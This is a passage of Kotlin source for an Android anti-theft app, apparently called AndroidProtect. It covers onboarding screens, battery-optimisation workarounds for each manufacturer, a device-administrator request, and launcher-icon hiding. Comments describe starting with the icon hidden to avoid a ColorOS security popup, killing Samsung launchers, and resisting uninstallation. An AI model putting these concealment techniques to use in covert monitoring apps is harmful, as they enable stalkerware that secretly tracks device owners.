                            Spacer(Modifier.height(12.dp))
                            Text("Proteção de Bateria", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "Para manter o monitoramento ativo com a tela desligada, desative a otimização de bateria para este app.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(14.dp))
                            val mfr = Build.MANUFACTURER.lowercase()
                            val br2 = Build.BRAND.lowercase()
                            Text(
                                when {
                                    "xiaomi" in mfr || "redmi" in br2 || "poco" in br2 ->
                                        "Procure \"Protect\" na lista → toque → \"Sem restrições\"."
                                    "samsung" in mfr ->
                                        "Confirme \"Permitir\" ou encontre Protect → Bateria → \"Sem restrições\"."
                                    "lge" in mfr || "lg" in br2 ->
                                        "Encontre \"Protect\" → selecione \"Sem restrições\" ou \"Não otimizado\"."
                                    "sony" in mfr ->
                                        "Desative STAMINA para Protect ou selecione \"Não otimizado\"."
                                    "asus" in mfr ->
                                        "Mude o filtro para 'Todos os apps' → Protect → \"Não otimizar\"."
                                    else ->
                                        "Encontre \"Protect\" na lista e selecione \"Sem restrições\"."
                                },
                                color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(18.dp))
                            if (isBatteryOk) {
                                Box(Modifier.fillMaxWidth().background(Color(0xFF1A3024), RoundedCornerShape(10.dp)).padding(12.dp), Alignment.Center) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(18.dp))
                                        Spacer(Modifier.width(8.dp))
                                        Text("Bateria configurada!", color = Color(0xFF39FF14), fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                                    }
                                }
                                Spacer(Modifier.height(14.dp))
                                Button(
                                    onClick = { step = 6 }, modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                                ) { Text("Próximo →", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp) }
                            } else {
                                Button(
                                    onClick = {
                                        val ok = runCatching { startActivity(batteryOptimizationIntent()) }.isSuccess
                                        if (!ok) runCatching { startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS)) }
                                    },
                                    modifier = Modifier.fillMaxWidth().height(52.dp), shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF39FF14))
                                ) { Text("⚡  Desativar Otimização", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 15.sp) }
                                Spacer(Modifier.height(10.dp))
                                TextButton(onClick = { step = 6 }) {
                                    Text("Pular esta etapa", color = Color(0xFF8E94A5), fontSize = 12.sp)
                                }
                            }
                        }

                        // ── 6: Administrador do dispositivo ───────────────────────
                        6 -> {
                            Text("⚙️", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text("Administrador do Dispositivo", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "Permite bloquear ou limpar o celular remotamente pelo painel, e dificulta a desinstalação do app.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(18.dp))
                            if (hasAdmin) {
                                Box(Modifier.fillMaxWidth().background(Color(0xFF1A3024), RoundedCornerShape(10.dp)).padding(12.dp), Alignment.Center) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(18.dp))
                                        Spacer(Modifier.width(8.dp))
                                        Text("Administrador ativo!", color = Color(0xFF39FF14), fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                                    }
                                }
                                Spacer(Modifier.height(14.dp))
                                Button(
                                    onClick = { step = 7 }, modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                                ) { Text("Concluir →", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp) }
                            } else {
                                Button(
                                    onClick = {
                                        adminLauncher.launch(
                                            Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                                                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
                                                putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                                                    "Ativa proteção contra desinstalação e permite bloqueio/limpeza remota.")
                                            }
                                        )
                                    },
                                    modifier = Modifier.fillMaxWidth().height(52.dp), shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF9900))
                                ) { Text("⚙️  Ativar Administrador", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 15.sp) }
                                Spacer(Modifier.height(10.dp))
                                TextButton(onClick = { step = 7 }) {
                                    Text("Pular esta etapa", color = Color(0xFF8E94A5), fontSize = 12.sp)
                                }
                            }
                        }

                        // ── 7: Concluído ──────────────────────────────────────────
                        else -> {
                            Text("✅", fontSize = 48.sp)
                            Spacer(Modifier.height(14.dp))
                            Text("Tudo configurado!", fontSize = 20.sp, fontWeight = FontWeight.Bold, color = Color(0xFF39FF14), textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "O AndroidProtect está ativo e monitorando este dispositivo. Você pode ocultar o app agora ou ajustar configurações avançadas.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(22.dp))
                            Button(
                                onClick = { onDone() }, modifier = Modifier.fillMaxWidth().height(52.dp),
                                shape = RoundedCornerShape(14.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                            ) { Text("Ver painel →", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp) }
                        }
                    }
                }
            }

            Spacer(Modifier.height(40.dp))
        }
    }

    // ── Card de compatibilidade por fabricante ─────────────────────────────────
    @Composable
    fun BrandCompatibilityCard() {
        val manufacturer = Build.MANUFACTURER.lowercase()
        val brand        = Build.BRAND.lowercase()

        // Detecta o fabricante e monta as instruções adequadas
        val (emoji, title, steps, settingsIntent) = remember {
            detectBrandConfig(manufacturer, brand)
        }

        // Só exibe se detectamos uma marca específica
        if (title.isBlank()) return

        SectionCard {
            Label("COMPATIBILIDADE ${Build.MANUFACTURER.uppercase()}")
            Spacer(Modifier.height(8.dp))
            Row(verticalAlignment = Alignment.CenterVertically) {
                Text(emoji, fontSize = 22.sp)
                Spacer(Modifier.width(8.dp))
                Text(title, color = Color(0xFFFFD700), fontSize = 13.sp, fontWeight = FontWeight.Bold)
            }
            Spacer(Modifier.height(8.dp))
            steps.forEachIndexed { i, step ->
                Text(
                    "${i + 1}. $step",
                    color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 16.sp,
                    modifier = Modifier.padding(bottom = 2.dp)
                )
            }
            if (settingsIntent != null) {
                Spacer(Modifier.height(10.dp))
                Button(
                    onClick = {
                        try { startActivity(settingsIntent) }
                        catch (e: Exception) {
                            startActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                                data = android.net.Uri.fromParts("package", packageName, null)
                            })
                        }
                    },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(12.dp),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1B2B4B))
                ) {
                    Text("⚙️  Abrir Configurações de Bateria", color = Color(0xFFFFD700), fontSize = 12.sp, fontWeight = FontWeight.Bold)
                }
            }
        }
    }

    // ── Ocultar / Mostrar ícone do launcher ──────────────────────────────────────
    // Usamos um <activity-alias> como ponto de entrada do launcher.
    // O alias começa DESABILITADO no manifesto — o ícone nunca aparece após instalação.
    // Isso evita o popup de segurança do Realme/ColorOS 12+ que é exibido quando um
    // app OCULTA um ícone já visível. A Activity principal permanece sempre ativa.

    /** Alias class name declarado no AndroidManifest. */
    private val LAUNCHER_ALIAS = "com.androidprotect.MainActivityAlias"

    /**
     * Oculta o ícone desabilitando o alias do launcher.
     *
     * Além de chamar setComponentEnabledSetting, envia ACTION_PACKAGE_CHANGED para
     * forçar o launcher a limpar o cache de ícones — necessário no Realme/ColorOS
     * e alguns outros OEMs que não atualizam o drawer imediatamente.
     * Um retry após 1,5s garante que o estado persiste mesmo em launchers lentos.
     */
    private fun hideLauncherIcon(context: Context) {
        val cn = ComponentName(context.packageName, LAUNCHER_ALIAS)
        fun doDisable() {
            try {
                context.packageManager.setComponentEnabledSetting(
                    cn,
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                val s = context.packageManager.getComponentEnabledSetting(cn)
                Log.d("MainActivity", "hideLauncherIcon: alias state após disable=$s (2=DISABLED)")
            } catch (e: Exception) {
                Log.e("MainActivity", "hideLauncherIcon setEnabled falhou: ${e.message}")
            }
        }
        doDisable()

        // Broadcast global — força Realme/ColorOS e outros launchers a atualizar o cache
        fun sendChangedBroadcast(pkg: String? = null) {
            try {
                val b = android.content.Intent(android.content.Intent.ACTION_PACKAGE_CHANGED).apply {
                    data = android.net.Uri.parse("package:${context.packageName}")
                    putExtra(android.content.Intent.EXTRA_CHANGED_COMPONENT_NAME_LIST, arrayOf(LAUNCHER_ALIAS))
                    putExtra(android.content.Intent.EXTRA_DONT_KILL_APP, true)
                    if (pkg != null) setPackage(pkg)
                }
                context.sendBroadcast(b)
            } catch (_: Exception) {}
        }
        sendChangedBroadcast()                               // broadcast global
        sendChangedBroadcast("com.sec.android.app.launcher") // Samsung HoneySpace
        sendChangedBroadcast("com.samsung.android.launcher")  // Samsung alternativo

        // Samsung HoneySpace não remove o ícone ao receber ACTION_PACKAGE_CHANGED —
        // só quando o processo reinicia e re-lê os pacotes instalados. Matar o
        // launcher força um restart limpo que não encontrará o alias desabilitado.
        if (android.os.Build.MANUFACTURER.lowercase() == "samsung") {
            try {
                val am = context.getSystemService(android.app.ActivityManager::class.java)
                am?.killBackgroundProcesses("com.sec.android.app.launcher")
                am?.killBackgroundProcesses("com.samsung.android.launcher")
                Log.d("MainActivity", "hideLauncherIcon: launcher Samsung encerrado para forçar refresh")
            } catch (e: Exception) {
                Log.w("MainActivity", "hideLauncherIcon: não conseguiu encerrar launcher: ${e.message}")
            }
        }

        // Retry após 1,5s — launchers lentos (Realme, Vivo) e Samsung com delay
        android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
            try {
                val state = context.packageManager.getComponentEnabledSetting(cn)
                Log.d("MainActivity", "hideLauncherIcon retry: state=$state")
                if (state != PackageManager.COMPONENT_ENABLED_STATE_DISABLED) {
                    doDisable()
                    sendChangedBroadcast()
                    sendChangedBroadcast("com.sec.android.app.launcher")
                }
            } catch (_: Exception) {}
        }, 1500)
    }

    /**
     * Tenta abrir diretamente a tela "Ocultar apps" do launcher do fabricante.
     * Percorre uma lista ordenada de ComponentNames conhecidas, da mais específica
     * para a mais genérica, e usa fallback se nenhuma funcionar.
     */
    private fun openLauncherHideSettings() {
        val mfr   = Build.MANUFACTURER.lowercase()
        val brand = Build.BRAND.lowercase()

        fun tryComponents(vararg pairs: Pair<String, String>): Boolean {
            for ((pkg, cls) in pairs) {
                if (runCatching {
                    startActivity(Intent().apply {
                        component = ComponentName(pkg, cls)
                        flags = Intent.FLAG_ACTIVITY_NEW_TASK
                    })
                }.isSuccess) return true
            }
            return false
        }

        val opened = when {
            "samsung" in mfr -> tryComponents(
                "com.sec.android.app.launcher" to "com.android.homescreen.settings.HideAppsActivity",
                "com.sec.android.app.launcher" to "com.android.homescreen.settings.HomeScreenSettingsActivity",
                "com.sec.android.app.launcher" to "com.sec.android.app.launcher.settings.LauncherSettingsActivity",
                "com.samsung.android.launcher" to "com.samsung.android.launcher.settings.LauncherSettingsActivity"
            )
            "xiaomi" in mfr || "redmi" in brand || "poco" in brand -> tryComponents(
                "com.miui.home" to "com.miui.home.launcher.settings.HideAppsActivity",
                "com.miui.home" to "com.miui.home.settings.SettingsMainActivity"
            )
            "huawei" in mfr || "honor" in brand -> tryComponents(
                "com.huawei.android.launcher" to "com.huawei.android.launcher.apphide.AppHideActivity",
                "com.huawei.android.launcher" to "com.huawei.android.launcher.settings.LauncherSettingsActivity",
                "com.honor.android.launcher"  to "com.honor.android.launcher.settings.LauncherSettingsActivity"
            )
            "oppo" in mfr || "realme" in brand || "coloros" in mfr -> tryComponents(
                "com.coloros.launcher" to "com.coloros.launcher.settings.LauncherSettingsActivity",
                "com.oppo.launcher"   to "com.oppo.launcher.settings.LauncherSettingsActivity",
                "com.realme.launcher" to "com.realme.launcher.settings.LauncherSettingsActivity"
            )
            "vivo" in mfr -> tryComponents(
                "com.vivo.launcher" to "com.vivo.launcher.settings.LauncherSettingsActivity",
                "com.bbk.launcher2" to "com.bbk.launcher2.settings.LauncherSettingsActivity"
            )
            else -> false
        }

        if (opened) return

        // Fallback 1: abre detalhes do app do launcher padrão
        val launcherPkg = runCatching {
            val homeIntent = Intent(Intent.ACTION_MAIN).addCategory(Intent.CATEGORY_HOME)
            packageManager.resolveActivity(homeIntent, 0)?.activityInfo?.packageName
        }.getOrNull()

        if (launcherPkg != null && launcherPkg != packageName) {
            if (runCatching {
                startActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                    data = Uri.parse("package:$launcherPkg")
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK
                })
            }.isSuccess) return
        }

        // Fallback 2: lista geral de apps
        runCatching {
            startActivity(Intent(Settings.ACTION_MANAGE_APPLICATIONS_SETTINGS).apply {
                flags = Intent.FLAG_ACTIVITY_NEW_TASK
            })
        }
    }

    /**
     * Restaura o ícone habilitando o alias do launcher.
     * Usado pelo SecretCodeReceiver para reabrir o app.
     */
    fun showLauncherIcon(context: Context) {
        try {
            context.packageManager.setComponentEnabledSetting(
                ComponentName(context.packageName, LAUNCHER_ALIAS),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) {
            Log.e("MainActivity", "showLauncherIcon falhou: ${e.message}")
        }
    }

    /** Retorna (emoji, título, passos, Intent) específicos para o fabricante. */
    private fun detectBrandConfig(manufacturer: String, brand: String): BrandConfig {
        return when {
            // ── Xiaomi / MIUI / Poco / Redmi ──────────────────────────────
            "xiaomi" in manufacturer || "redmi" in brand || "poco" in brand -> BrandConfig(
                emoji = "📱",
                title = "Xiaomi/MIUI: Ative o Início Automático",
                steps = listOf(
                    "Abra 'Segurança' → 'Início automático'",
                    "Ative 'Protect' na lista",
                    "Em 'Bateria' → 'Economizador de bateria' → 'Sem restrições' para Protect",
                    "Desative 'Otimização de MIUI' em Sobre o telefone (se disponível)"
                ),
                settingsIntent = miuiBatteryIntent()
            )
            // ── Huawei / EMUI / Honor ──────────────────────────────────────
            "huawei" in manufacturer || "honor" in brand -> BrandConfig(
                emoji = "📱",
                title = "Huawei/EMUI: App Protegido",
                steps = listOf(
                    "Abra 'Gerenciador de Telefone' → 'Aplicativos protegidos'",
                    "Ative a proteção para 'Protect'",
                    "Em 'Configurações de bateria' → desative otimização para Protect",
                    "Vá em Configurações → Apps → Protect → Permissões → Início automático"
                ),
                settingsIntent = huaweiBatteryIntent()
            )
            // ── Samsung / OneUI ────────────────────────────────────────────
            "samsung" in manufacturer -> BrandConfig(
                emoji = "📱",
                title = "Samsung OneUI: Bateria em Segundo Plano",
                steps = listOf(
                    "Configurações → Cuidados do dispositivo → Bateria",
                    "Toque nos 3 pontos → Configurações → Apps em suspensão",
                    "Remova 'Protect' da lista de apps suspensos",
                    "Em Apps → Protect → Bateria → selecione 'Sem restrições'"
                ),
                settingsIntent = samsungBatteryIntent()
            )
            // ── Oppo / ColorOS / Realme ────────────────────────────────────
            "oppo" in manufacturer || "realme" in brand -> BrandConfig(
                emoji = "📱",
                title = "Oppo/Realme: Gerenciador de Inicialização",
                steps = listOf(
                    "Configurações → Bateria → Outros → Modo de energia de app",
                    "Selecione 'Protect' → 'Sem restrições'",
                    "Configurações → Gerenciamento de Apps → Protect → Inicialização automática → Ativar"
                ),
                settingsIntent = oppoBatteryIntent()
            )
            // ── Vivo / FuntouchOS / OriginOS ──────────────────────────────
            "vivo" in manufacturer -> BrandConfig(
                emoji = "📱",
                title = "Vivo: Consumo de Energia em Segundo Plano",
                steps = listOf(
                    "Configurações → Bateria → Gerenciar consumo de energia de app",
                    "Selecione 'Protect' → 'Não restringir'",
                    "Configurações → Apps → Protect → Permissões → Execução em segundo plano → Ativar"
                ),
                settingsIntent = vivoBatteryIntent()
            )
            // ── OnePlus / OxygenOS ─────────────────────────────────────────
            "oneplus" in manufacturer -> BrandConfig(
                emoji = "📱",
                title = "OnePlus: App Auto-Launch",
                steps = listOf(
                    "Configurações → Bateria → Otimização de bateria",
                    "Selecione 'Protect' → 'Não otimizar'",
                    "Configurações → Apps → Protect → permissão de inicialização automática"
                ),
                settingsIntent = genericBatteryIntent()
            )
            // ── Motorola ───────────────────────────────────────────────────
            "motorola" in manufacturer || "moto" in brand -> BrandConfig(
                emoji = "📱",
                title = "Motorola: Bateria Adaptativa",
                steps = listOf(
                    "Configurações → Bateria → Gerenciamento de bateria",
                    "Desative 'Bateria adaptativa' OU adicione Protect às exceções",
                    "Configurações → Apps → Protect → Bateria → Sem restrições"
                ),
                settingsIntent = genericBatteryIntent()
            )
            // ── LG ─────────────────────────────────────────────────────────
            "lge" in manufacturer || "lg" in brand -> BrandConfig(
                emoji = "📱",
                title = "LG: Smart Battery / Economy Mode",
                steps = listOf(
                    "Configurações → Geral → Bateria e economia de energia",
                    "Toque em 'Uso da bateria por aplicativos'",
                    "Encontre 'Protect' e selecione 'Sem restrições'",
                    "Configurações → Geral → Apps → Protect → Bateria → Sem otimização"
                ),
                settingsIntent = lgBatteryIntent()
            )
            // ── Sony / Xperia ───────────────────────────────────────────────
            "sony" in manufacturer || "xperia" in brand -> BrandConfig(
                emoji = "📱",
                title = "Sony Xperia: STAMINA Mode",
                steps = listOf(
                    "Configurações → Bateria → STAMINA mode → desative para Protect",
                    "Ou: Configurações → Apps → Protect → Bateria → Não otimizado",
                    "Configurações → Apps → Protect → permissão 'Executar em segundo plano'"
                ),
                settingsIntent = genericBatteryIntent()
            )
            // ── Asus / ZenUI / ROG Phone ────────────────────────────────────
            "asus" in manufacturer -> BrandConfig(
                emoji = "📱",
                title = "Asus: Mobile Manager / Auto-start",
                steps = listOf(
                    "Configurações → Bateria → Otimização de bateria",
                    "Mude o filtro para 'Todos os apps' → selecione Protect → 'Não otimizar'",
                    "Gerenciador do Telefone Asus → Boost → Auto-start → ative Protect"
                ),
                settingsIntent = genericBatteryIntent()
            )
            // ── Meizu / Flyme ───────────────────────────────────────────────
            "meizu" in manufacturer -> BrandConfig(
                emoji = "📱",
                title = "Meizu / Flyme: AutoStart",
                steps = listOf(
                    "Configurações → Bateria → Modos de energia → Protect → Sem restrições",
                    "Gerenciador de segurança Flyme → Permissões → Inicialização automática → ative Protect"
                ),
                settingsIntent = genericBatteryIntent()
            )
            // ── Infinix / Tecno / itel (Transsion) ──────────────────────────
            "infinix" in manufacturer || "tecno" in brand || "itel" in brand -> BrandConfig(
                emoji = "📱",
                title = "Infinix/Tecno: App Management",
                steps = listOf(
                    "Configurações → Bateria → App Management",
                    "Selecione 'Protect' → 'Sem restrições'",
                    "Configurações → Bateria → Apps em segundo plano → ative Protect"
                ),
                settingsIntent = genericBatteryIntent()
            )
            else -> BrandConfig("", "", emptyList(), null)
        }
    }

    private data class BrandConfig(
        val emoji: String,
        val title: String,
        val steps: List<String>,
        val settingsIntent: Intent?
    )

    /**
     * Retorna o intent adequado para a tela de escolha de otimização de bateria,
     * detectando automaticamente o fabricante.
     */
    private fun batteryOptimizationIntent(): Intent {
        val mfr = Build.MANUFACTURER.lowercase()
        val br  = Build.BRAND.lowercase()
        return when {
            "xiaomi" in mfr || "redmi" in br || "poco" in br -> miuiBatteryIntent()
            "huawei" in mfr || "honor" in br                  -> huaweiBatteryIntent()
            "samsung" in mfr                                  -> samsungBatteryIntent()
            "oppo" in mfr || "realme" in br                   -> oppoBatteryIntent()
            "vivo" in mfr                                     -> vivoBatteryIntent()
            "lge" in mfr || "lg" in br                        -> lgBatteryIntent()
            else                                              -> genericBatteryIntent()
        }
    }

    private fun miuiBatteryIntent(): Intent {
        // A tela "SubSettings" com BatteryOptimizationFragment não filtra pelo
        // extra "package" em MIUI/HyperOS — ela resolve, mas abre os detalhes de
        // bateria do último app visitado (tela ERRADA, ex.: outro app instalado).
        // A opção confiável é a lista de otimização de bateria do próprio Android,
        // onde o usuário busca "Protect" e seleciona "Sem restrições".
        return genericBatteryIntent()
    }

    private fun huaweiBatteryIntent() = runCatching {
        Intent().apply {
            component = android.content.ComponentName(
                "com.huawei.systemmanager",
                "com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity"
            )
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
    }.getOrElse { genericBatteryIntent() }

    /**
     * Abre a tela de bateria do Samsung Device Care.
     *
     * Tenta múltiplos caminhos de componente em ordem, pois cada versão do One UI
     * usa um pacote/Activity diferente:
     *  - One UI 6 (Android 14) / One UI 5 (Android 13): lool / BatteryActivity
     *  - One UI 4 (Android 12) / One UI 3 (Android 11): lool / BatteryActivity (mesmo)
     *  - One UI 2 (Android 10) / One UI 1 (Android 9): sm / BatteryActivity (pacote antigo)
     *  - Galaxy chineses / SM-*CN: sm_cn / BatteryActivity
     *  - Fallback: configurações de otimização de bateria do sistema (ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS)
     */
    private fun samsungBatteryIntent(): Intent {
        val pm = packageManager
        val candidates = listOf(
            // One UI 3-6 (Android 11-14) — caminho principal
            "com.samsung.android.lool" to "com.samsung.android.sm.battery.ui.BatteryActivity",
            // One UI 3-6 — tela de apps em suspensão (alternativa)
            "com.samsung.android.lool" to "com.samsung.android.sm.battery.ui.SleepingAppsActivity",
            // One UI 1-2 (Android 9-10) — pacote legado
            "com.samsung.android.sm" to "com.samsung.android.sm.battery.ui.BatteryActivity",
            // Dispositivos Galaxy chineses (CN)
            "com.samsung.android.sm_cn" to "com.samsung.android.sm.battery.ui.BatteryActivity",
            // One UI muito antigo (pré-One UI 1)
            "com.samsung.android.sm" to "com.samsung.android.sm.ui.battery.BatteryActivity"
        )
        for ((pkg, cls) in candidates) {
            try {
                val intent = Intent().apply {
                    component = android.content.ComponentName(pkg, cls)
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK
                }
                // Verifica se o componente existe antes de retorná-lo
                if (pm.resolveActivity(intent, 0) != null) {
                    return intent
                }
            } catch (_: Exception) { /* tenta próximo */ }
        }
        // Fallback: configurações de otimização de bateria do Android (funciona em todos os OEMs)
        return genericBatteryIntent()
    }

    private fun oppoBatteryIntent(): Intent {
        val pm = packageManager
        // Caminhos conhecidos do ColorOS (Oppo/Realme) — testados em ColorOS 11, 12, 13, 14
        val candidates = listOf(
            // ColorOS 12+ / Realme UI 3+
            "com.coloros.oppoguardelf" to "com.coloros.powermanager.fuelgauge.PowerUsageSummary",
            // ColorOS 11 / Realme UI 2
            "com.oppo.safe" to "com.oppo.safe.permission.startup.StartupAppListActivity",
            // Realme UI 4+ (baseado em ColorOS 14)
            "com.oplus.battery" to "com.oplus.battery.PowerUsageSummaryActivity",
            // ColorOS 13 alternativo
            "com.coloros.oppoguardelf" to "com.coloros.oppoguardelf.activity.MainActivityNew",
            // Fallback Oppo mais antigo
            "com.oppo.battery" to "com.oppo.battery.PowerUsageSummaryActivity"
        )
        for ((pkg, cls) in candidates) {
            try {
                val intent = Intent().apply {
                    component = android.content.ComponentName(pkg, cls)
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK
                }
                if (pm.resolveActivity(intent, 0) != null) return intent
            } catch (_: Exception) { }
        }
        return genericBatteryIntent()
    }

    private fun vivoBatteryIntent() = runCatching {
        Intent().apply {
            component = android.content.ComponentName(
                "com.vivo.abe",
                "com.vivo.applicationbehaviorengine.ui.ExcessivePowerManagerActivity"
            )
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
    }.getOrElse { genericBatteryIntent() }

    private fun lgBatteryIntent() = runCatching {
        // LG G-series / V-series com LG UX / Android stock
        Intent().apply {
            component = android.content.ComponentName(
                "com.lge.pm",
                "com.lge.pm.MainActivity"
            )
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
    }.getOrElse {
        // Fallback: tela padrão de otimização de bateria
        genericBatteryIntent()
    }

    private fun genericBatteryIntent(): Intent {
        // ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS abre a lista de todos os apps
        // onde o usuário pode encontrar e configurar o Protect.
        // Não usar ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS: no Xiaomi/MIUI e Android 14+
        // esse intent abre a tela de detalhes de bateria de um app ERRADO (tela errada).
        return Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
    }

    // ── Shared composables ────────────────────────────────────────────────────
    @Composable
    fun SectionCard(content: @Composable ColumnScope.() -> Unit) {
        Card(
            modifier = Modifier
                .fillMaxWidth()
                .padding(bottom = 20.dp)
                .border(1.dp, Color(0xFF252630), RoundedCornerShape(16.dp)),
            colors = CardDefaults.cardColors(containerColor = Color(0xFF12141D)),
            shape = RoundedCornerShape(16.dp)
        ) { Column(Modifier.padding(20.dp), content = content) }
    }

    @Composable
    fun Label(text: String) =
        Text(text, fontSize = 11.sp, color = Color(0xFF8E94A5), fontWeight = FontWeight.Bold, letterSpacing = 1.sp)

    @Composable
    fun StatusBadge(active: Boolean) =
        Box(
            Modifier
                .background(if (active) Color(0xFF1E3A24) else Color(0xFF3A1E24), RoundedCornerShape(50.dp))
                .padding(horizontal = 14.dp, vertical = 6.dp)
        ) {
            Text(
                if (active) "ATIVO" else "INATIVO",
                color = if (active) Color(0xFF39FF14) else Color(0xFFFF3838),
                fontSize = 11.sp, fontWeight = FontWeight.Bold
            )
        }

    @Composable
    fun PermRow(label: String, granted: Boolean, onActivate: (() -> Unit)? = null) {
        Row(
            Modifier.fillMaxWidth().padding(vertical = 6.dp),
            Arrangement.SpaceBetween, Alignment.CenterVertically
        ) {
            Text(label, color = Color.White, fontSize = 13.sp, modifier = Modifier.weight(1f))
            if (granted) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(17.dp))
                    Spacer(Modifier.width(4.dp))
                    Text("OK", color = Color(0xFF39FF14), fontSize = 12.sp, fontWeight = FontWeight.Bold)
                }
            } else if (onActivate != null) {
                TextButton(
                    onClick = onActivate,
                    contentPadding = PaddingValues(horizontal = 10.dp, vertical = 4.dp),
                    colors = ButtonDefaults.textButtonColors(contentColor = Color(0xFF00CFFF))
                ) {
                    Text("Ativar", fontSize = 12.sp, fontWeight = FontWeight.Bold)
                }
            } else {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Icon(Icons.Default.Warning, null, tint = Color(0xFFFF9900), modifier = Modifier.size(17.dp))
                    Spacer(Modifier.width(4.dp))
                    Text("Pendente", color = Color(0xFFFF9900), fontSize = 12.sp)
                }
            }
        }
    }

    @Composable
    fun SmsPermRow(label: String, granted: Boolean, onActivate: () -> Unit) {
        Row(
            Modifier.fillMaxWidth().padding(vertical = 6.dp),
            Arrangement.SpaceBetween, Alignment.CenterVertically
        ) {
            Text(label, color = Color.White, fontSize = 13.sp, modifier = Modifier.weight(1f))
            if (granted) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(17.dp))
                    Spacer(Modifier.width(4.dp))
                    Text("OK", color = Color(0xFF39FF14), fontSize = 12.sp, fontWeight = FontWeight.Bold)
                }
            } else {
                TextButton(
                    onClick = onActivate,
                    contentPadding = PaddingValues(horizontal = 10.dp, vertical = 4.dp),
                    colors = ButtonDefaults.textButtonColors(contentColor = Color(0xFF00CFFF))
                ) {
                    Text("Ativar", fontSize = 12.sp, fontWeight = FontWeight.Bold)
                }
            }
        }
    }

    @Composable
    fun neonOutlinedColors() = OutlinedTextFieldDefaults.colors(
        focusedBorderColor = Color(0xFF00D2FF),
        unfocusedBorderColor = Color(0xFF252630),
        focusedLabelColor = Color(0xFF00D2FF),
        cursorColor = Color(0xFF00D2FF),
        focusedTextColor = Color.White,
        unfocusedTextColor = Color.White
    )

    // ── Private helpers ───────────────────────────────────────────────────────
    private fun launchService() {
        AntiTheftService.serverIpAddress = SERVER_HOST
        AntiTheftService.linkToken = prefs.getString("link_token", "") ?: ""
        prefs.edit().putString("server_ip", SERVER_HOST).putBoolean("auto_start", true).apply()
        val intent = Intent(this, AntiTheftService::class.java).putExtra("SERVER_IP", SERVER_HOST)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent)
            else startService(intent)
        } catch (e: Exception) { Log.e("MainActivity", "Start service failed: ${e.message}") }
    }

    private fun startPermissionFlow() {
        val basicNeeded = buildList {
            if (!hasPermission(Manifest.permission.ACCESS_FINE_LOCATION)) {
